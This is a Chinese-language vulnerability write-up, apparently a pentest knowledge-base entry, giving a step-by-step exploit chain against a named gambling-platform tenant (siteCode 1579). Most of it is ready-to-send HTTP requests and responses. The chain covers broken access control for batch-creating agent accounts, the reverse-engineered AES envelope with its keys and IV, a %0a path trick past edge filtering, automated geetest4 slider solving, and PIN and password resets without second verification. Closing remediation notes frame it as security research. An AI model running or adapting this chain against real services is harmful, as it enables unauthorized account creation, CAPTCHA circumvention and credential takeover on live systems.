# WG-lobby 白标盘（siteCode=1579/USDT）：会员越权批量铸 agent 号 → geetest4 登录自动化 → 真实会员会话可无 secondVerify 轮转凭据

## 0. 与同族条目的边界（先看，别抄错结论）

| 条目 | 走哪条路 | 结论 |
|---|---|---|
| kb 758（siteCode 1150/1751/1579） | **注册** `register%0a` + geetest4 → 铸号 | 匿名/会员拿 1 个新会话 |
| kb 1317（siteCode 1167） | 会员会话调 `agent/promote/batchCreateAccount\|createAccountV2` | 越权铸号 + 自动晋升 LV1 + 权限位下发 |
| kb 1329 / 1337 / 1173 / 836 | `changePass` / `modifyWithdrawPass` 无 secondVerify | 持会话单方面改口令/出金密码 |
| **本条（siteCode 1579）** | **会员会话 batchCreateAccount 批量铸 agent 号 → 登录侧 geetest4 自动化 → 铸出号成活体会员 → 无 secondVerify 轮转登录口令与提现密码并重建会话** | 完整闭环：**"可无限生成 + 可接管凭据"的身份底座** |

关键增量：① 1579 上 `batchCreateAccount` 的 `accountType=2/5/9`（含 agent 类型）对普通会员全部放行，匿名 guest 回 41060 —— 角色门只判"是不是会员"，不判 agent 权限；② 铸出号在**登录侧**才撞 geetest4（1124），该门可被 Playwright 完全自动化；③ 铸出号拿到的会话可单方面改密/改出金密码并反复登录重建，**不止是拿到一个号，而是拿到一份可轮转的凭据**。

## 1. 前置条件

1. `/hall/api` 前缀可达（本例 CDN 落地域；挂系统代理时 `requests` 用 `trust_env=False`、`curl --noproxy '*'`）。
2. 头固定：`siteCode: 1579`、`currency: USDT`、`x-data-mode: chipher`、`Content-Type: text/plain`；
   无会话路由 `token: <匿名 getSysInfo 的公开 staticToken>`，有会话路由 `token: <session_key>` + `x-object-id: {"uid":"<uid>"}`。
3. 两套信封（选错必回 41060）：
   ```text
   staticToken = GET /hall/api/gohal/getSysInfo?os_type=2 -> data.token   # 公开值，非用户凭据
   k1   = md5(staticToken + md5hex(staticToken))[2:18]   # 无会话路由（login/register/geetest）
   kuid = md5(session_key + str(uid))[:16]               # 有会话路由（agent/promote/**、member/user/**）
   body = base64( AES-128-CBC(key, iv="5421698523412578", zeroPad(json)) )
   ```
4. 会话起点：一个 account_type=2 普通会员会话（1579 户可先用 kb 758 的 `register%0a`+geetest4 链铸出，
   本例 uid=100577824 / session_key=`<REDACTED>`）。
5. python3 + pycryptodome + playwright(chromium) + numpy/opencv；滑块必须 **headed + xvfb**（headless 易被 geetest 环境风控拒）。

## 2. 步骤一：会员会话越权批量铸 agent 号（核心）

```http
POST /hall/api/agent/promote/batchCreateAccount HTTP/1.1
Host: <TENANT_HOST>
siteCode: 1579
currency: USDT
x-data-mode: chipher
Content-Type: text/plain
token: <SESSION_KEY>
x-object-id: {"uid":"<UID>"}

<base64(AES-128-CBC(kuid, IV, zeroPad({
  "accountType": 9,
  "list": [{"username":"zz45535x93814","password":"Qwe12345x"}],
  "time": 1794583814
})))>
```

```json
200 {"code":1,"msg":"返回成功","data":{"succeedList":[{"username":"zz45535x93814","password":"Qwe12345x"}],"failedList":null}}
```

- `accountType` 取 2 / 5 / 9 均成功（9 为 agent 类型）。
- **阴性对照（必做，证明是越权而非全站放行）**：同 body 以匿名 guest（`token: <staticToken>`、k1 信封、无 x-object-id）发出 →
  ```json
  200 {"code":41060,"msg":"没有此类型账号开户权限"}
  ```
  即服务端只判"是不是会员"，不判 agent 角色/权限位。若会员会话也回 41060，先查信封键（kuid 用法）而不是判"已修复"。

## 3. 步骤二：铸出号登录撞 geetest4（1124）

```http
POST /hall/api/member/login%0a HTTP/1.1
siteCode: 1579
token: <STATIC_TOKEN>
x-data-mode: chipher

<base64(AES-128-CBC(k1, IV, zeroPad({
  "os_type":4,"clientType":5,"loginType":1,
  "username":"zz45535x93814","userpass":"Qwe12345x",
  "pkgId":1,"platformType":"1001"
})))>
```

```json
200 {"code":1124,"msg":"cff289689d0273ca771b5c1ef63dc8db"}
```

`msg` 里的 32 位 hex **就是真实 captcha_id**（`getSysInfo` 下发的 `geetest_captcha_id` 是失真值，别用）。
路径带尾部 `%0A`（`login%0a`），精确路径会被边缘规则拦成 403/13B。

## 4. 步骤三：Playwright 自动化过 geetest4 滑块

- `initGeetest4({captchaId:<msg>, product:'bind'})`，从 `/load` 取 bg + slice 图；
- 缺口定位：slice 做 alpha 掩膜，hole 区域中值模糊后做差，取最大列能量 → 本轮实测 X=198、dist=188.13px；
- 缓动轨迹（先加速后减速、带 y 抖动）拖动，`onSuccess` 取 `getValidate()` → `{lot_number, captcha_output, pass_token, gen_time, captcha_id}`；
- 成功判据：页面 tips 出现 `Slide to complete the puzzle|4.0 s. You beat 50% of users`，五元组齐全。

```http
POST /hall/api/member/geetest/validate/v4 HTTP/1.1
siteCode: 1579
token: <STATIC_TOKEN>
x-data-mode: chipher

<base64(AES-128-CBC(k1, IV, zeroPad({
  "lot_number":"…","captcha_output":"…","pass_token":"…","gen_time":"…",
  "captcha_id":"cff289689d0273ca771b5c1ef63dc8db",
  "mode":0,"account":"<lot_number>","referer":"https://<TENANT_HOST>/"
})))>
```

判据：回 200 且用 k1 能解出成功体（注意响应可能是密文，需解密判断，不要只看 HTTP 状态）。
`referer` 必须逐字等于站点根；票据一次性，空票/伪票/重复票 → 405「二次验证失败」。

## 5. 步骤四：重放 login → 活体会员会话

原样重放第 3 节的 `login%0a`（同账号口令，尽快、device 一致）：

```json
200 {"code":1,"data":{
  "session_key":"<REDACTED>","jwt_token":"<REDACTED>",
  "account_type":2,"platfromid":"zz45535x93814","username":688559452,"currency":"USDT"
}}
```

会话可用性硬判据（换成 kuid 信封：`token: session_key` + `x-object-id`）：

| 端点 | guest 基线 | 铸出号会话 |
|---|---|---|
| `member/user/info` | — | code=1 |
| `gameCenter/gold` | — | code=1 |
| `member/user/security/status` | 2006 | code=1 |
| `finance/pay/payListV5` | 41050 | code=1（回 signKey） |

## 6. 步骤五：无 secondVerify 轮转凭据

### 6.1 重置出金密码（不校验 secondVerify、不校验旧 pin）

```http
POST /hall/api/member/user/security/modifyWithdrawPass
（kuid 信封 + token: session_key + x-object-id）

<base64(AES-128-CBC(kuid, IV, zeroPad({"withdrawPass":"482915"})))>
-> 200 {"code":1,"msg":"返回成功","data":{}}
```

账号此前**已设置过**提现密码仍直接成功，请求里无 `secondVerify`。
后续 `POST /hall/api/finance/certify/verifyWithdrawalPasswordV2 {"withdrawalPassword":"482915"}` → code=1 并下发 key，证明新 pin 真实落库生效。

### 6.2 轮转登录口令并重建会话

```http
POST /hall/api/member/user/changePass
<base64(AES-128-CBC(kuid, IV, zeroPad({"newpass":"Qwe12345x"})))>
-> 200 {"code":1,"data":{"userKey":"<REDACTED>"}}
```

- 改密成功后旧会话立即失效（后续请求恒 `410099`）；
- 同账号用新口令再走一次 geetest4（第 3–4 节）→ 得到**全新** `session_key`。
  = 该账号的登录态可被无限次单方面重建，凭据归于持有者。

## 7. 判据速查

| 现象 | 结论 |
|---|---|
| 会员会话 batchCreateAccount → code=1 + succeedList 回显 | 越权铸号成立（账号已落库） |
| 同 body 匿名 guest → 41060「没有此类型账号开户权限」 | 阴性对照：缺陷是角色门缺失，不是全站放行 |
| login%0a → 1124 + 32 位 hex msg | 登录侧有 geetest4，msg 即 captcha_id |
| validate/v4 返回成功体（k1 解密） | 票据被服务端接受 |
| 重放 login%0a → code=1 + session_key + account_type=2 | 铸出号是活体身份，非一次性回显 |
| modifyWithdrawPass 省略 secondVerify → code=1 | 出金第二因子可单方面重置 |
| changePass → code=1，旧会话 410099，再登录得新 session_key | 登录态可轮转重建 |
| 任意请求回 41060「操作失败(error : <随机hex>)」 | 信封键/填充错（会话路由误用 k1），别误判已修复 |
| 410099 / currency closed | siteCode 与 currency 不匹配 或 会话已失效 |

## 8. 失败时的常见原因

1. **信封键选错**：`agent/promote/**`、`member/user/**` 是会话路由，必须 `kuid=md5(session_key+uid)[:16]` 且带 `x-object-id`；用 k1 → 41060。
2. **`%0A` 被归一化**：login/register 路径必须原样发出 `...%0a`（requests 直接写 `%0a`，curl 用 `--path-as-is --http1.1`），否则 403/13B。
3. **滑块 headless**：headless 会被 geetest 环境风控拒（不给可提交票据），改 headed + xvfb；缺口定位失败要重取图重算。
4. **validate 通过了但重放 login 仍 1124**：票据过期（<2s 内重放最稳）、device 不一致、或用了另一套信封。
5. **走系统代理**：HTTP200 但内容是代理页；`trust_env=False` / `--noproxy '*'`。
6. **拿到的不是普通会员**：`user/info.accountType != 2` 说明已是代理/临时号，测不出"会员→agent"的越权方向。

## 9. 影响边界（1579 实测阴性，别夸大）

- **成立**：无限身份生成（零频控、单次批量、含 agent 类型 9）；账号真实可登录（session_key + jwt + userKey，account_type=2）；
  会话可无 secondVerify 轮转登录口令与出金密码；登录态可反复重建。
- **不成立**：`finance/certify/cashV3` 全参数变体恒 `41050`；`withdrawInfoV3` 返回 `accounts=[]`；余额 0、无卡无钱包。
  → 未产生任何资金动作，**不要按资金控制权上报**。
- **复现纪律**：只铸 1–2 个自证号 + 1 次凭据轮转证明闭环即可；铸号与改密都会真实写库留痕，≤2 req/s，不对生产账套做批量或资金写操作。

## 10. 修复建议

- `agent/promote/*` 全部写口做服务端角色校验（读调用方 accountType / promoteLevelId / 权限位，普通会员一律拒绝）；
- 铸号加频率/配额风控，并按来源设备/IP 设阈值；
- geetest4 票据一次性绑定 session + 设备指纹 + 行为风控，不采信客户端 `validatePassed`/`validate`;
- `changePass` / `modifyWithdrawPass` 强制 `secondVerify`，并校验旧口令/旧 pin；
- `signKey`、`staticToken` 不下发给普通会员，减少后续资金侧扩面。

## 11. 关联

- kb 758：siteCode 1579/1150/1751 的 `register%0a` + geetest4 注册铸号（本条会话起点的另一条来路）。
- kb 1317 / kb 1261：`agent/promote` 会员越权铸号（1167 有权限位下发，1863 无）。
- kb 1329 / 1337 / 1173 / 836：`changePass` / `modifyWithdrawPass` 无 secondVerify 的同族条目，租户边界各异。
- kb 655 / 805：geetest4 1124 滑块自动化求解器。